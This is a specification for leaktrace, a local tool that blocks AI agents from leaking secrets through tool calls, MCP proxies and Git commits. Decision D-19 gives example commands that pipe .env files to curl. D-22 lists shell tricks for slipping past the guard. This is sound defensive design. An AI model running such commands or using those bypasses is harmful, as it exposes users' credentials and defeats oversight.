# leaktrace v0.1 Specification

**Status:** Frozen for v0.1 implementation, with the live agent tool guard, MCP result masking, shell side-effect guard, and monitor audit revisions of 2026-12-27, 2026-12-28, and 2026-12-29 · **Date:** 2026-12-26 · **License:** MIT
**Canonical source:** this file. `AGENTS.md`, `CLAUDE.md`, and `.cursor/rules/leaktrace.mdc` point here.

The interview was interrupted before the answers were recorded. The recommended choices from that interview are locked below as v0.1 defaults. Change a locked choice only by changing this file first (Section 15). The 2026-12-27 revision adds D-17 and extends the runtime guard with live agent tool-call blocking (Sections 9.6 and 11.6), as requested by the user. A second 2026-12-27 revision adds D-18 and opt-in MCP tool-result masking (Sections 9.6 and 11.6). A third 2026-12-27 revision adds D-19 and shell side-effect blocking for sensitive file-to-network flows where the secret value is absent from command arguments (Sections 9.6 and 12). A 2026-12-28 revision adds D-20, opt-in Claude Code hook result masking, and an opt-in sensitive-file read gate (Sections 9.6, 11.6, 12, and 13). A second 2026-12-28 revision adds D-21, opt-in monitor mode for the pre-tool-use hook and MCP proxy, local monitor counts keyed only by tool, category, and finding hash, and the `audit` command (Sections 6.8, 9.6, 11.1, 11.6, 11.7, 12, 13, and 14). A third 2026-12-28 revision adds D-22, shell guard bypass hardening for heredocs, `xargs`, `find -exec`, `eval`/`source`, encoders, extra file descriptors, globs, loops, and control keywords, plus seeded fuzz tests for termination and fail-closed behavior (Sections 2, 4, 9.6, 12, 13, 14, and 15). A 2026-12-29 refactor splits the shell guard into the `shell_guard/` package (`parsing.py`, `state.py`, `paths.py`, `sinks.py`, `analysis.py`, and public facade `__init__.py`) and consolidates shared quoting and glob helpers with no behavior change (Sections 3, 4, 9.6, and 14).

---

## 1. Purpose and scope

leaktrace is a local-first Stateful AI Guardrail and Leak Forensics tool. It links three layers through one provenance memory:

1. **Runtime guard (`leaktrace.guard`, `leaktrace.tool_guard`, `leaktrace.shell_guard`, `leaktrace.mcp_proxy`).** The `@trace_guard` decorator fingerprints secrets entering an AI call, records their source, and blocks secrets leaving the call. The live agent tool guard blocks secrets in AI agent tool-call arguments before shell, web, or MCP tools run. Its MCP proxy can opt in to mask detected secrets in tool results before they reach the agent. Both live entry points can opt in to monitor mode: they record blocks that would have happened in local counts and let the tool call continue.
2. **Local indexers (`leaktrace.indexers`).** The `.env` indexer and the Claude Code session indexer record where a secret existed before it leaked.
3. **Scanner and CLI (`leaktrace.cli`, `leaktrace.git_scanner`).** Commands scan staged Git changes, unpushed commits, CI ranges, and logs. Each finding is cross-checked against provenance memory and shown with a lineage trace. `leaktrace audit` prints local monitor counts by tool, category, and finding hash.

The default path is fully offline. The only optional network call goes to a local Ollama server on the loopback interface.

**v0.1 non-goals:** hosted services, dashboards, automatic credential rotation, automatic Git history rewriting, provider SDK adapters, database encryption, key management, remote Ollama servers, and full-history scanning by default. leaktrace does not replace a complete secrets scanner or a secret manager.

## 2. Locked v0.1 decisions

| ID | Area | Locked contract |
|---|---|---|
| D-01 | Existing draft | Complete and harden the existing uncommitted draft. Audit every module against this spec. Do not restart from scratch. |
| D-02 | Database location | Use `<config_dir>/.leaktrace/provenance.db` when a `.leaktrace.toml` exists. Without a config, use `<repo_root>/.leaktrace/provenance.db` when `.leaktrace/` exists there. Otherwise use `~/.leaktrace/provenance.db`. An explicit `memory.db_path` or `LEAKTRACE_DB_PATH` wins. |
| D-03 | Hashing | Store spec-exact, unkeyed SHA-256 hashes and domain-separated SHA-256 n-gram hashes. Do not add keyed hashing in v0.1. Protect the DB with file permissions. |
| D-04 | Guard API | `@trace_guard` is a generic decorator for sync and async functions, methods, and sync/async generators. It extracts text from strings and nested containers, including OpenAI/Anthropic-style message and tool-call shapes. It imports no provider SDK. |
| D-05 | Inbound secrets | A secret entering a guarded call is fingerprinted and allowed. It is never blocked or redacted by default. |
| D-06 | Outbound policy | Block every outbound deterministic finding, whether known or new. Attach provenance when a match exists. Semantic findings also block when the Ollama layer is enabled. |
| D-07 | Streams | Buffer the whole stream by default, scan it, then emit or raise before the first chunk. Windowed streaming is opt-in through `stream_mode="window"` and has a documented holdback limit. |
| D-08 | Git diff scope | `--staged`, `--unpushed`, and `--ci` scan added lines only. Removed lines and unchanged context do not trigger findings. `--log` scans whole logs. |
| D-09 | Missing upstream | `--unpushed` scans commits reachable from `HEAD` that are not reachable from any remote-tracking ref. If no remote-tracking ref exists, scan all non-merge commits reachable from `HEAD` and print a warning. |
| D-10 | Claude scope | Index Claude Code sessions related to the current workspace by default (`claude_scope = "repo"`). `claude_scope = "all"` indexes every supported transcript. |
| D-11 | Claude file reads | Record sensitive file reads and writes from Claude tool calls as separate zero-plaintext access events. Link them to lineage; store no file contents. |
| D-12 | Log inputs | `--log PATH` accepts one file or a directory, recursive. Directory scans skip symlinks, binaries, and oversized files with a warning. |
| D-13 | Exit and failure policy | Exit `0` for clean, `1` for findings, and `2` for usage, configuration, or runtime errors. Without `--strict`, Ollama failure falls back to deterministic-only mode with a warning. With `--strict` and Ollama requested, failure exits `2`. |
| D-14 | Ollama privacy | Allow loopback URLs only. Redact deterministic secrets before any text is sent to Ollama. Redact model explanations before display. |
| D-15 | Coverage | Use the draft catalogue: OpenAI, Anthropic, AWS key ID and secret, GitHub classic and PAT, Stripe, Slack token and webhook, PEM/PGP private keys, JWT, generic assignments, entropy, Base64/hex, and URL inspection. Do not add more providers in v0.1. |
| D-16 | Agent docs | `SPEC.md` is canonical. Ship `AGENTS.md` for Freebuff, `CLAUDE.md` for Claude Code, and `.cursor/rules/leaktrace.mdc` for Cursor. All three defer to this file. |
| D-17 | Live agent tool guard | Tool-call arguments are outbound: block every deterministic or provenance finding before the tool runs. Tool results are inbound: never block them; index detected secrets as `TOOL_CALL` provenance and record sensitive-file access metadata. The live guard never calls Ollama. |
| D-18 | MCP result masking | Opt-in through `leaktrace mcp-guard --mask-results` (default off). Result provenance is observed first when a response matches a remembered tool call, then detected secrets in server `result` or `error` payloads are replaced with masked previews before forwarding. In mask mode, malformed server lines, batch arrays, mixed `result`/`error` responses, and over-depth or over-cap JSON-looking strings fail closed instead of forwarding raw content. Masking never blocks a valid result and never exposes a raw value. |
| D-19 | Shell side-effect guard | `ToolGuard.check_tool_call` blocks shell-like tool command fields that would send a sensitive local file's contents to a network sink, even when no secret text appears in the arguments (for example `cat .env | curl -d @- https://...` or `curl -d @.env https://...`). It analyzes shell syntax and data flow lexically without reading files, using the Section 8.3 sensitive-path rules. Unsafe commands raise `LeakBlockedError` with a safe `SHELL_EXFILTRATION` finding. |
| D-20 | Hook result masking and read gate | `agent-hook claude post-tool-use --mask-results` (default off) observes first, then replaces detected and provenance secrets in `tool_response` with masked previews through `hookSpecificOutput.updatedToolOutput`, preserving the response shape. It prints no decision when unchanged, and fails closed by stopping the turn (`continue:false`) when masking cannot be done safely. `agent-hook claude pre-tool-use --block-sensitive-reads` and `mcp-guard --block-sensitive-reads` (default off) block read-like tools and recognized shell reads of sensitive local files with a safe `SENSITIVE_FILE_READ` finding. Both are lexical and store no raw values. |
| D-21 | Monitor mode and local audit trail | `agent-hook claude pre-tool-use --monitor` and `mcp-guard --monitor` (default off) evaluate tool-call arguments, shell side effects, and enabled sensitive-read checks as usual, but record each would-be block in local counts instead of stopping the tool call. Counts are keyed only by sanitized tool name, finding category, and a domain-separated SHA-256 finding hash; no raw values, previews, arguments, paths, or session IDs are stored in monitor counts. `leaktrace audit` prints the counts. A monitor audit-write failure still fails closed. |
| D-22 | Shell guard bypass hardening and fuzz checks | The bounded lexical shell guard also models heredocs and here-strings, `xargs`, `find -exec`/`-execdir`, `eval` and `source`, encoder and archive output files, extra file descriptors, glob patterns, `for`/`while`/`until` loops, and leading `if`/`then`/`elif`/`else`/`!` control keywords. Deterministic seeded fuzz tests check termination and fail-closed behavior. It still never reads files, resolves links, or executes commands; unmodeled or over-limit constructs fail closed, and safe local reads stay allowed. |

Additional runtime decisions:

- Python **3.11+**, packaged with **hatchling**, version **0.1.0**, MIT license.
- Runtime dependencies are exactly `typer`, `rich`, `pydantic`, and `httpx`. Dev dependencies are `pytest` and `pytest-asyncio`. Use the standard library for SQLite, Git subprocesses, hashing, JSON, and parsing.
- The console entry point is `leaktrace = leaktrace.cli:app`. `python -m leaktrace` must also work.
- The system Python on this machine is 3.9.6 and is **not supported**. Use `uv` with a managed Python 3.11+ environment.
- Commands in scope are `init`, `install-hooks`, `scan`, `agent-hook`, `mcp-guard`, and `audit`. Do not add other commands. No scan JSON output mode or extra flags beyond those named in this spec.

## 3. Architecture and data flow

```mermaid
flowchart LR
    ENV[".env* files"] --> EI["EnvIndexer"]
    CC["~/.claude transcripts"] --> CI["ClaudeCodeIndexer"]
    IN["Guarded inputs"] --> G["trace_guard"]
    EI -->|"hashes + masks"| MEM[("Provenance Memory<br/>SQLite WAL")]
    CI -->|"hashes + masks + access events"| MEM
    G -->|"hashes + masks"| MEM
    G --> OUD["Outbound check"]
    AG["Agent tool call<br/>Claude hook / MCP"] --> TG["ToolGuard"]
    TG -->|"block secret in arguments"| AG
    TG -->|"opt-in monitor: record would-be blocks, allow"| MON["monitor_counts<br/>tool + category + hash + count"]
    TG -->|"opt-in mask tool results"| AG
    TG -->|"hashes + masks + access events"| MEM
    TG --> LIN
    MON --> AUD["leaktrace audit"]
    DET["Detector<br/>deterministic"] --> OUD
    MEM --> OUD
    SC["Git / CI / log scanner"] --> DET
    SC --> MEM
    DET --> SEM["Ollama semantic layer<br/>optional, loopback only"]
    OUD --> SEM
    DET --> LIN["forensics.py<br/>Lineage + findings"]
    SEM --> LIN
    MEM --> LIN
    LIN --> OUT["Rich panel / LeakBlockedError / exit code"]
```

**Data flow rules**

- Indexers and the guard write only hashes, masked previews, and origin metadata to memory. Raw secret values stay in process memory only.
- Detection is stateless. Lineage always comes from a provenance lookup after detection.
- The guard scans inputs before calling the wrapped function. It scans outputs before returning them.
- The live agent tool guard treats tool-call arguments as outbound and blocks deterministic or provenance findings before the tool runs. Tool results are inbound: they are never blocked, detected secrets are recorded as `TOOL_CALL` provenance, and sensitive file reads/writes are recorded as access events. It does not run the semantic layer. When MCP result masking is enabled, detected secrets in matching MCP tool-call result or error payloads are masked after provenance observation and before forwarding; this mode is off by default. When Claude Code hook result masking is enabled, the post-tool-use hook uses the same observation-then-masking flow and returns a shape-preserving `updatedToolOutput` JSON decision only when a value changed. Opt-in `--block-sensitive-reads` blocks read-like tools and recognized shell reads of sensitive local files before the tool runs; it is off by default. Opt-in monitor mode uses the same checks but records would-be blocks as local counts by sanitized tool name, finding category, and finding hash, then lets the call continue; `leaktrace audit` renders those counts. Monitor mode never records clean calls, and a failed count write fails closed.
- Scans run the `.env` and Claude indexers before detection, when enabled.
- The semantic layer is optional and never changes deterministic results.

**Module dependency order**

`models` → `errors` → `config` → `detector`, `memory_store` → `semantic` → `forensics` → `indexers`, `stream_buffer`, `guard` → `shell_guard` → `tool_guard` → `mcp_proxy` → `git_scanner` → `cli`.

Lower modules must not import higher modules. `models` imports no project module. `errors.LeakBlockedError` imports `ForensicFinding` from `models`. `forensics` owns shared finding assembly, lineage and file-access attachment, semantic-to-finding conversion, and remediation helpers. `guard` re-exports `LeakBlockedError` and `trace_guard`. `shell_guard` is a package that owns bounded lexical shell side-effect analysis and safe finding construction for shell-like tool fields: `parsing.py` holds pure quote-aware lexing, heredocs, tokenization, grammar, and redirection parsing; `state.py` holds bounded taint state, models, variable tracking, and command-word and wrapper preparation; `paths.py` holds path, sensitive-path, glob, and brace matching; `sinks.py` holds network sink and output artifact policy; `analysis.py` holds recursive command analysis and the public risk entry points; and `__init__.py` holds the public facade, tool/field scope, and safe finding construction. `tool_guard` owns live agent tool-call policy and calls `shell_guard` for shell side effects; `mcp_proxy` owns MCP stdio framing and writes only MCP protocol bytes to stdout. `cli` is the only module that prints user-facing output or calls `sys.exit`/`typer.Exit`; it renders findings built below it and holds no detection, lineage, or remediation policy.

## 4. Repository layout and module ownership

```text
leaktrace/
├── pyproject.toml                    # exists; keep hatchling, deps, script entry point
├── README.md                         # add: install, quick start, CLI, guard, limits, security
├── LICENSE                           # add: MIT
├── SPEC.md                           # this file; canonical contract
├── AGENTS.md                         # Freebuff/Codex project instructions
├── CLAUDE.md                         # Claude Code project instructions
├── .cursor/rules/leaktrace.mdc       # Cursor always-apply rule
├── .gitignore                        # exists; ignore .leaktrace/ state, not .leaktrace.toml
├── .github/workflows/ci.yml          # GitHub Actions: run tests on pushes and pull requests
├── src/leaktrace/
│   ├── __init__.py                   # exists; public exports, __version__
│   ├── __main__.py                   # exists; python -m leaktrace
│   ├── cli.py                        # add: Typer app, Rich panels, init, hooks, scan, audit
│   ├── config.py                     # exists; extend settings and path resolution
│   ├── detector.py                   # exists; audit and harden deterministic engine
│   ├── errors.py                     # exists; add guard-safe error messages as needed
│   ├── forensics.py                  # add: finding assembly, lineage, remediation
│   ├── git_scanner.py               # add: Git/log scanning and unified-diff parsing
│   ├── guard.py                      # add: TraceGuard, trace_guard
│   ├── shell_guard/                  # bounded lexical shell side-effect analysis
│   │   ├── __init__.py               # public API, tool/field scope, safe finding
│   │   ├── analysis.py               # recursive command analysis and risk entry points
│   │   ├── parsing.py                # pure quote-aware lexing, heredocs, tokenizer, grammar
│   │   ├── paths.py                  # path, sensitive-path, glob, and brace matching
│   │   ├── sinks.py                  # network sink and output artifact policy
│   │   └── state.py                  # bounded taint state, models, variable/argv tracking
│   ├── tool_guard.py                 # add: ToolGuard, Claude Code hook adapter
│   ├── mcp_proxy.py                  # add: guarded MCP stdio proxy
│   ├── memory_store.py               # exists; add file-access events, permissions
│   ├── models.py                     # exists; add file-access evidence model/fields
│   ├── semantic.py                   # exists; add loopback policy and hardening
│   ├── stream_buffer.py              # add: buffered and windowed stream control
│   └── indexers/
│       ├── __init__.py               # exists; exports
│       ├── env_indexer.py            # exists; audit and align with spec
│       └── claude_indexer.py         # exists; extend scope, file-access events, filters
└── tests/
    ├── conftest.py                   # synthetic fixtures, temp Git repos, no real HOME/network
    ├── test_config.py
    ├── test_detector.py
    ├── test_memory_store.py
    ├── test_semantic.py
    ├── test_indexers.py
    ├── test_forensics.py
    ├── test_guard.py
    ├── test_tool_guard.py
    ├── test_shell_guard.py            # shell guard bypass corpus and seeded fuzz checks
    ├── test_git_scanner.py
    └── test_cli.py
```

**Implementation status (after Step 12):** all modules in the layout exist and are implemented against this spec: core modules, `semantic.py`, `forensics.py`, `stream_buffer.py`, `guard.py`, the `shell_guard/` package, `tool_guard.py`, `mcp_proxy.py`, both indexers, `git_scanner.py`, and `cli.py`. The bounded shell side-effect analyzer lives in `shell_guard/` (`parsing.py`, `state.py`, `paths.py`, `sinks.py`, `analysis.py`, and public facade `__init__.py`); `tool_guard.py` calls it from `check_tool_call` for shell flows and optional sensitive-read detection. Claude Code post-tool-use masking and the pre-tool-use read gate are opt-in; `mcp-guard` also accepts the read gate. Tests exist for config, memory store, detector, semantic, forensics, guard, shell guard, tool guard, indexers, Git/log scanning, and CLI (including real temporary Git hook runs and a real fake MCP stdio server). `README.md` and MIT `LICENSE` are present. `DEFAULT_CONFIG_TEXT` in `config.py` matches the Section 5 template. Step 5 verification passed on 2026-12-27 (full suite 452 tests, live dry run, zero-plaintext checks). Step 6 verification passed on 2026-12-27: `uv run pytest -q` (473 tests after the audit fixes), `uv run leaktrace --help` (five commands), a live dry run in a temporary Git repo and isolated HOME covering staged scanning, Claude Code hook blocking and `TOOL_CALL` lineage, MCP proxy blocking/forwarding, and zero-plaintext checks of SQLite, WAL/SHM sidecars, and captured output all passed. Step 7 verification passed on 2026-12-27: `uv run pytest -q tests/test_tool_guard.py tests/test_forensics.py` (40 passed) and the full `uv run pytest -q` suite (477 passed). Step 8 verification passed on 2026-12-27: `uv run pytest -q` (483 tests passed after adding opt-in MCP result masking and closing audit gaps), covering `ToolGuard.mask_tool_result`, `mcp-guard --mask-results`, nested and escaped JSON masking, provenance-preserving masked results, default-off forwarding, and fail-closed handling for malformed server lines, batch arrays, mixed result/error responses, and over-depth or over-cap results. Step 9 verification passed on 2026-12-27: `uv run pytest -q` (490 tests passed after adding bounded lexical shell side-effect blocking for pipelines, inline uploads, redirections, substitutions, nested shells, variables, groups, temp-file taint, network sinks, safe local commands, field scoping, and fail-closed limits), plus `uv run leaktrace --help`. Step 10 verification passed on 2026-12-28: `uv run pytest -q` (502 tests passed after adding opt-in Claude Code hook result masking and the sensitive-read gate, including the live-guard path and failure hardening), `uv run leaktrace --help` (five commands), and a live dry run in a temporary Git repo with isolated HOME covering shape-preserving hook masking, clean silent hook output, fail-closed `continue:false` stop output, sensitive-read gating for read tools and shell readers, MCP read gating before server dispatch, and zero-plaintext checks of DB/WAL and captured output.

Step 11 verification passed on 2026-12-28: `GITHUB_ACTIONS=true CI=true uv run pytest -q` (513 tests passed after audit fixes), `uv run leaktrace --help` (six commands), and a live dry run in a temporary Git repo with isolated HOME covering monitor-mode pre-tool-use hooks (secret and read gate) with exit 0 and empty output, default enforcement still exiting 2, `mcp-guard --monitor --block-sensitive-reads` forwarding would-be blocked calls, `leaktrace audit` printing only complete `tool=... category=... count=... hash=...` rows at 30, 80, and 120 columns, and zero-plaintext checks of DB/WAL and captured output all passed.

Step 12 verification passed on 2026-12-28: `GITHUB_ACTIONS=true CI=true uv run pytest -q` (669 tests passed), `uv run pytest -q tests/test_shell_guard.py tests/test_tool_guard.py` (211 passed), `git diff --check`, `uv run leaktrace --help` (six commands), and a live dry run in a temporary directory with isolated HOME covering fifteen hardened shell-guard bypass scenarios (including `-c` positionals, directory archives, `read -u`, `builtin`, rule-based globs, and brace/ANSI-C paths) through `agent-hook claude pre-tool-use`, literal-secret masking, a clean command, `mcp-guard` blocking an `xargs` exfiltration call with a safe `-32001` error, and zero-plaintext checks of DB/WAL and captured output all passed. Seeded fuzz checks use fixed seeds for termination and fail-closed behavior; fuzz tests do not prove absence of bypasses.

Shell guard package split verification passed on 2026-12-29: `uv run pytest -q` (673 tests passed), `uv run pytest -q tests/test_shell_guard.py tests/test_tool_guard.py` (215 passed), `git diff --check`, and `uv run leaktrace --help`; focused tests cover the consolidated quoting/glob helpers, taint-state methods, and public package exports, and the split analyzer matched the pre-split module on the bypass corpus, direct parsing, quoting, and glob helper checks, and 10,000 seeded random commands.

**Module ownership**

| Module | Owns | Must not |
|---|---|---|
| `config.py` | TOML defaults, env overrides, project/workspace/DB/Claude path resolution | Read secrets or print output |
| `models.py` | Pydantic models, masks, labels, enums | Store raw values in public models |
| `memory_store.py` | Schema, WAL, hashing, TTL, exact/partial lookup, access events, monitor counts | Log or return raw secrets |
| `detector.py` | Signatures, entropy, placeholders, decoders, URL inspection, dedupe, redaction | Do I/O, network, or provenance lookup |
| `semantic.py` | Ollama HTTP client, loopback check, prompt, parser, fallback policy | Print output or store raw text |
| `forensics.py` | Finding assembly, lineage and file-access attachment, semantic-to-finding conversion, remediation helper, monitor finding hash | Import `guard`, `git_scanner`, or `cli`; print output; write raw secrets |
| `indexers/*` | Read local files, create provenance/access records | Store file contents or follow unsafe symlinks |
| `stream_buffer.py` | Holdback, scanning boundary logic for streams | Import provider SDKs |
| `guard.py` | Decoration, extraction, inbound/outbound policy | Print output or let raw values escape in errors |
| `shell_guard/` | Bounded lexical shell side-effect analysis for shell-like tool fields, sensitive-read detection for the optional read gate, and safe `SHELL_EXFILTRATION` finding construction; focused modules for parsing, taint state, paths/globs, sink policy, and analysis | Open files, resolve symlinks, execute commands, make network calls, or store raw command text, paths, values, or secrets |
| `tool_guard.py` | Live agent tool-call checking, opt-in monitor recording, optional sensitive-read gating, tool-result provenance and access observation, opt-in MCP and Claude Code hook result masking, Claude Code hook input parsing; calls `shell_guard` for shell side effects and shell reads | Make Ollama calls, print user-facing output, duplicate shell analysis, or store raw values or file contents |
| `mcp_proxy.py` | MCP stdio JSON-RPC framing, request/response matching, opt-in result masking, fail-closed error responses | Interpret tool-specific policy beyond `ToolGuard` and its masking helper, print user-facing output, or use a shell |
| `git_scanner.py` | Git commands, pure diff-parsing and log-enumeration helpers, semantic chunking | Use a shell, emit unsanitized output, or duplicate lineage/remediation logic |
| `cli.py` | Argument validation, pipeline, Rich rendering, hooks, audit counts display, exit codes | Put policy logic in presentation code |

## 5. Configuration contract

`leaktrace init` writes this file as `.leaktrace.toml` at the current working directory:

```toml
[detection]
entropy_threshold = 4.5
entropy_min_length = 24
generic_min_length = 8
enable_decoders = true
enable_url_inspector = true
max_decode_depth = 3
max_decodes = 64

[memory]
# db_path = ".leaktrace/provenance.db"   # empty or absent: auto-resolve below
ttl_days = 30
ngram_size = 8
min_partial_ngram_hits = 2

[ollama]
enabled = false
url = "http://localhost:11434"
model = "qwen2.5-coder:3b"
timeout_seconds = 20.0

[indexers]
env_enabled = true
claude_enabled = true
claude_scope = "repo"                     # "repo" or "all"
# claude_dir = "~/.claude"

[guard]
block_outbound = true
stream_mode = "buffer"                   # "buffer" or "window"
holdback_chars = 256                     # 16..4096, used only in window mode

[scanner]
max_log_bytes = 52428800
```

**Validation.** Defaults apply when a key is absent. Unknown keys are ignored. Invalid types or ranges raise `ConfigError` and exit `2`. Bounds: `0 < entropy_threshold <= 8`; `entropy_min_length >= 16`; `generic_min_length >= 6`; `0 <= max_decode_depth <= 8`; `0 <= max_decodes <= 1000`; `ttl_days > 0`; `6 <= ngram_size <= 32`; `1 <= min_partial_ngram_hits <= 32`; `timeout_seconds > 0`; `16 <= holdback_chars <= 4096`; `max_log_bytes >= 1024`. `stream_mode` must be `buffer` or `window`; `claude_scope` must be `repo` or `all`. An explicitly empty `db_path` is treated as absent.

**Single source of truth for defaults.** The Pydantic settings models in `config.py` define field names and default values. The TOML block above is the `init` template. A test must assert that parsing `DEFAULT_CONFIG_TEXT` yields a default `AppConfig()` and that every key in this section is present, so template, models, and this section cannot drift.

**Loading and precedence (highest first).**

1. `--ollama` or `--strict` CLI flags. `--ollama` enables Ollama for that run only. `--strict` does not enable Ollama by itself.
2. Environment overrides: `LEAKTRACE_OLLAMA`, `LEAKTRACE_OLLAMA_URL`, `LEAKTRACE_OLLAMA_MODEL`, `LEAKTRACE_DB_PATH`, `LEAKTRACE_TTL_DAYS`, `LEAKTRACE_CLAUDE_DIR`, `LEAKTRACE_CLAUDE_SCOPE`. Boolean overrides accept `1`, `true`, `yes`, or `on` (case-insensitive) as true; other values are false. `LEAKTRACE_OLLAMA=false` can disable a config-enabled Ollama layer.
3. The nearest `.leaktrace.toml`, found from the start directory upward. For CLI commands, the start directory is the current working directory. For `TraceGuard`, it is the explicit `root` argument, otherwise the current working directory at first call.
4. Built-in defaults.

**Path terms.**

- `cwd`: the invocation directory (or the guard `root` override).
- `config_dir`: the directory containing the nearest `.leaktrace.toml`, if one exists.
- `repo_root`: the Git work-tree root for `cwd` (from `git rev-parse --show-toplevel`), if `cwd` is inside one.
- `workspace_root`: `repo_root` when it exists; otherwise `config_dir` when it exists; otherwise `cwd`. `init` always uses `cwd` as its root. Indexers scan `workspace_root`; Git paths and relative source locations are shown relative to it.

**Provenance DB resolution (D-02).**

1. `memory.db_path` or `LEAKTRACE_DB_PATH`: expand `~`. Use an absolute path as given. Resolve a relative path against `config_dir` if a config exists, otherwise against `workspace_root`.
2. A config exists: `<config_dir>/.leaktrace/provenance.db`.
3. No config, but `<repo_root>/.leaktrace/` exists: `<repo_root>/.leaktrace/provenance.db`.
4. Otherwise: `~/.leaktrace/provenance.db`.

A `:memory:` path is accepted for tests and embedding. Missing parent directories for the DB are created with mode `0700` when leaktrace creates a state directory.

**Claude directory.** `indexers.claude_dir` or `LEAKTRACE_CLAUDE_DIR`, with `~` expanded. Default: `~/.claude`. A missing directory is not an error.

**Ollama request rule.** Enablement precedence is: (1) an explicit guard `ollama=True` or `ollama=False`; (2) `LEAKTRACE_OLLAMA` when set (`true`/`false`); (3) `[ollama].enabled`; (4) default false. Guard `ollama=None` defers to (2)-(4). For CLI scans, `--ollama` forces true; otherwise (2)-(4) apply. `--strict` and guard `strict=True` only change behavior when Ollama is requested. A non-loopback `ollama.url` raises `ConfigError` when Ollama is requested. Valid hosts are `localhost`, `127.0.0.1`, `::1`, or any IP address for which `ipaddress.ip_address(...).is_loopback` is true. HTTP and HTTPS are allowed. URL userinfo, query strings, and fragments are rejected. The HTTP client must ignore proxy environment variables (`trust_env=False`) and must not follow redirects.

## 6. Zero-plaintext provenance memory

### 6.1 Security invariants

- Raw secret values, decoded forms of raw secrets, and unmasked substrings beyond the preview **must never** be written to SQLite, WAL or shared-memory sidecar files, log files, exception messages, CLI output, or captured test output.
- SQL statements use bound parameters only. No raw value is ever formatted into SQL text.
- Every value written to SQLite is one of: a SHA-256 hex digest, a masked preview, an enum/type, a path/location, a session key, a timestamp, or a tool name. A path or location that contains a detected secret is sanitized before storage so the secret appears only as its masked preview.
- Logs and warnings name files, line numbers, error classes, and counts. They never include scanned content.
- File-backed databases run in WAL mode. SQLite connections set `foreign_keys = ON`, `busy_timeout = 5000` ms (configurable in the constructor for tests), and `synchronous = NORMAL`. A new connection is opened per operation; an in-memory database reuses one protected connection. Thread access is guarded by a re-entrant lock.
- The state directory and database are local artifacts. `.leaktrace/` is always Git-ignored; `.leaktrace.toml` is meant to be committed.

### 6.2 Masking and hashing

- `mask_secret(value)`: if `len(value) <= 8`, return `****`; otherwise return `value[:4] + "****" + value[-4:]`. Example shape: `sk-p****89aB`. This preview is the only intentional plaintext-derived data at rest.
- `secret_sha256(value)`: lowercase hex SHA-256 of `value.encode("utf-8")` with no key or salt. This is the exact-match key.
- `ngram_hashes(value, n)`: if `len(value) < n`, return `[]`. Otherwise hash every contiguous window `value[i:i+n]` as lowercase hex SHA-256 of `f"lt-ngram-v1:{n}:{window}".encode("utf-8")`. Deduplicate while preserving first-seen order. The domain prefix keeps n-gram digests distinct from exact digests. Schema version is `v1`.
- `ngram_size` defaults to `8`. On a new database, the first opening client writes its size to `metadata`. Later clients use the stored value and ignore a different configured value, so all n-grams in one DB share one length.
- Partial matching needs at least `ngram_size + min_partial_ngram_hits - 1` contiguous characters (defaults: 8 + 2 - 1 = 9).

### 6.3 Schema

The schema is created idempotently when `ProvenanceMemory` opens a database:

```sql
CREATE TABLE IF NOT EXISTS fingerprints (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    secret_sha256 TEXT NOT NULL,
    ngram_hashes TEXT NOT NULL,              -- JSON array of hex digests
    masked_preview TEXT NOT NULL,
    secret_type TEXT NOT NULL,
    source_type TEXT NOT NULL,
    source_location TEXT NOT NULL,
    session_id TEXT NOT NULL DEFAULT '',
    created_at TEXT NOT NULL,                -- UTC ISO-8601
    last_seen_at TEXT NOT NULL,
    expires_at TEXT NOT NULL,
    UNIQUE(secret_sha256, source_type, source_location, session_id)
);
CREATE INDEX IF NOT EXISTS idx_fingerprints_sha ON fingerprints(secret_sha256);
CREATE INDEX IF NOT EXISTS idx_fingerprints_expires ON fingerprints(expires_at);

CREATE TABLE IF NOT EXISTS ngram_index (
    ngram_hash TEXT NOT NULL,
    fingerprint_id INTEGER NOT NULL REFERENCES fingerprints(id) ON DELETE CASCADE,
    PRIMARY KEY (ngram_hash, fingerprint_id)
);
CREATE INDEX IF NOT EXISTS idx_ngram_hash ON ngram_index(ngram_hash);

CREATE TABLE IF NOT EXISTS file_access_events (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    file_path TEXT NOT NULL,                 -- workspace-relative or normalized absolute POSIX path
    tool_name TEXT NOT NULL,                 -- Read, Write, Edit, MultiEdit, NotebookEdit
    event_kind TEXT NOT NULL CHECK (event_kind IN ('read', 'write')),
    session_id TEXT NOT NULL DEFAULT '',
    source_location TEXT NOT NULL,
    created_at TEXT NOT NULL,
    last_seen_at TEXT NOT NULL,
    expires_at TEXT NOT NULL,
    UNIQUE(file_path, tool_name, event_kind, session_id, source_location)
);
CREATE INDEX IF NOT EXISTS idx_access_session ON file_access_events(session_id);
CREATE INDEX IF NOT EXISTS idx_access_path ON file_access_events(file_path);
CREATE INDEX IF NOT EXISTS idx_access_expires ON file_access_events(expires_at);

CREATE TABLE IF NOT EXISTS monitor_counts (
    tool_name TEXT NOT NULL,
    category TEXT NOT NULL,
    finding_hash TEXT NOT NULL,
    count INTEGER NOT NULL CHECK (count > 0),
    PRIMARY KEY (tool_name, category, finding_hash)
);

CREATE TABLE IF NOT EXISTS metadata (
    key TEXT PRIMARY KEY,
    value TEXT NOT NULL
);
```

`session_id` is stored as an empty string when absent and exposed as `None`. Timestamps are UTC ISO-8601 strings; comparisons use UTC. `file_access_events.created_at` is the first time the event was seen and is exposed as `occurred_at`.

### 6.4 Writes, refresh, and expiry

- `record(raw_value, secret_type, source_type, source_location, session_id=None, ttl_days=None)` requires a non-empty raw value. It computes hashes and preview, purges expired rows, then upserts on `(secret_sha256, source_type, source_location, session_id)`. On conflict it refreshes n-gram hashes, preview, type, `last_seen_at`, and `expires_at`; `created_at` is preserved. It returns a `ProvenanceEntry` containing no raw value.
- `ttl_days` defaults to `[memory].ttl_days`. Non-positive TTLs are rejected. Expiry is `now + ttl_days`.
- N-gram index rows are replaced for the fingerprint on each write. `fingerprint_id` links to the owning fingerprint.
- `record_file_access(file_path, tool_name, event_kind, session_id, source_location, ttl_days=None)` upserts on the event unique key with the same TTL refresh rules. It accepts only `read` or `write` as `event_kind`. Callers sanitize secret-bearing paths with `forensics.sanitize_file_access_path(file_path, detector=...)` before calling it. The helper runs deterministic detection with entropy disabled on the full path and on path-separator-delimited segments, and replaces detected spans with masked previews. Ordinary long local paths remain unchanged.
- Expired fingerprints and access events are excluded from every read. Writes and `purge_expired()` hard-delete expired rows and their n-gram rows. Expiry never exposes expired origins.
- Idempotent re-indexing updates `last_seen_at` and TTL instead of creating duplicate origins for the same location.

### 6.5 Exact and partial lookup

